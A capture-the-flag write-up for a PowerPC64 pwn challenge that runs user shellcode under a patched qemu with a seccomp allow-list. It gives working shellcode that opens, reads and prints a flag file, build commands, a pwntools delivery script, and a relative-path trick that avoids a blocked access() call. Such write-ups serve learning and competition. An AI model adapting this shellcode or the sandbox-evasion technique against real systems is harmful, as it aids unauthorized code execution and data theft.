# speed4 — CTF Writeup

**Category:** pwn  
**Architecture:** PowerPC64 Big-Endian (ELF V1)  
**Challenge:** `nc speed4.play.ctf.se 9922`

---

## Overview

The binary runs under a custom `qemu-ppc64` emulator that intercepts a magic `prctl` call to install a restrictive seccomp filter on the host. We must inject shellcode that reads `./flag` and prints it to stdout — within the sandbox constraints.

---

## Recon

```bash
file speed4
# ELF 64-bit MSB executable, 64-bit PowerPC, Power ELF V1 ABI, statically linked
```

The challenge ships:
- `speed4` — statically linked PPC64 BE binary
- `qemu-ppc64` — patched qemu-user emulator

### Binary behavior

The binary prompts for a shellcode size and bytes, then executes the shellcode with `blr` (branch to link register). The shellcode region is `mprotect`'d to `R+X` before execution — **no writes to .text**.

### Sandbox: custom prctl hook

The target binary calls `prctl(0x1337, ...)` (magic value). The patched qemu intercepts this in `do_prctl` and installs a seccomp BPF filter on the **host** (x86_64) allowing only:

| Host syscall | # |
|---|---|
| read | 0 |
| write | 1 |
| open | 2 |
| exit / exit_group | 60 / 231 |

Default action: `SECCOMP_RET_TRAP` → SIGSYS → process killed.

---

## Key Obstacles

### 1. Shellcode region is R+X only

The mmap'd region holding our shellcode is made non-writable before execution. Any attempt to write embedded data via the shellcode itself will segfault.

**Fix:** Use the guest stack as a writable buffer — `addi r28, r1, -1024` gives ~1KB below `sp`.

### 2. Absolute paths trigger qemu `access()` → SIGSYS

qemu-user's `path()` helper prepends an emulation prefix and calls `access(prefixed_path, F_OK)` for every **absolute** path passed to file syscalls. `access` is host syscall 21 — not in the allow-list → SIGSYS.

```asm
# BAD — triggers access() → SIGSYS
addi 3, 31, path - 1b
path: .asciz "/flag"
```

**Fix:** Use a **relative path**. qemu's `path()` short-circuits when `name[0] != '/'` and returns the string unchanged, going directly to `openat(AT_FDCWD, "flag", ...)`.

```asm
path: .asciz "flag"   # relative — no access() call, no SIGSYS
```

---

## Exploit

### PPC64 shellcode

```asm
.text
.global _start
_start:
    bl 1f
1:  mflr 31                    # r31 = PC anchor (bl;mflr trick)
    addi 28, 1, -1024          # r28 = writable buffer on stack

    # open("flag", O_RDONLY, 0)
    addi 3, 31, path - 1b
    li   4, 0
    li   5, 0
    li   0, 5                  # PPC64 sys_open = 5
    sc
    mr   30, 3                 # save fd

    # read(fd, buf, 1024)
    mr   3, 30
    mr   4, 28
    li   5, 1024
    li   0, 3                  # sys_read = 3
    sc
    mr   29, 3                 # save nread

    # write(1, buf, nread)
    li   3, 1
    mr   4, 28
    mr   5, 29
    li   0, 4                  # sys_write = 4
    sc

    # exit_group(0)
    li   3, 0
    li   0, 234                # sys_exit_group = 234
    sc

path: .asciz "flag"
```

### Build

```bash
powerpc64-linux-gnu-as -mbig -mpower9 -o sc.o sc.S
powerpc64-linux-gnu-objcopy -O binary -j .text sc.o sc.bin
```

### Deliver

```python
from pwn import *
sc = open("sc.bin", "rb").read()
io = remote("speed4.play.ctf.se", 9922)
io.recvuntil(b"Size: ")
io.sendline(str(len(sc)).encode())
io.recvuntil(b"Reading ")
io.send(sc)
print(io.recvall(timeout=4).decode())
```

---

## Flag

```
midnight{...}
```

---

## Summary

| Step | Detail |
|------|--------|
| Target arch | PPC64 BE (ELF V1) |
| Sandbox | qemu prctl(0x1337) → seccomp allow-list |
| Allowed syscalls | open, read, write, exit |
| Key pitfall | Absolute paths → qemu `access()` → SIGSYS |
| Fix | Relative path `"flag"` bypasses qemu path translation |
| Writable memory | Guest stack (`r1 - 1024`), not shellcode region |
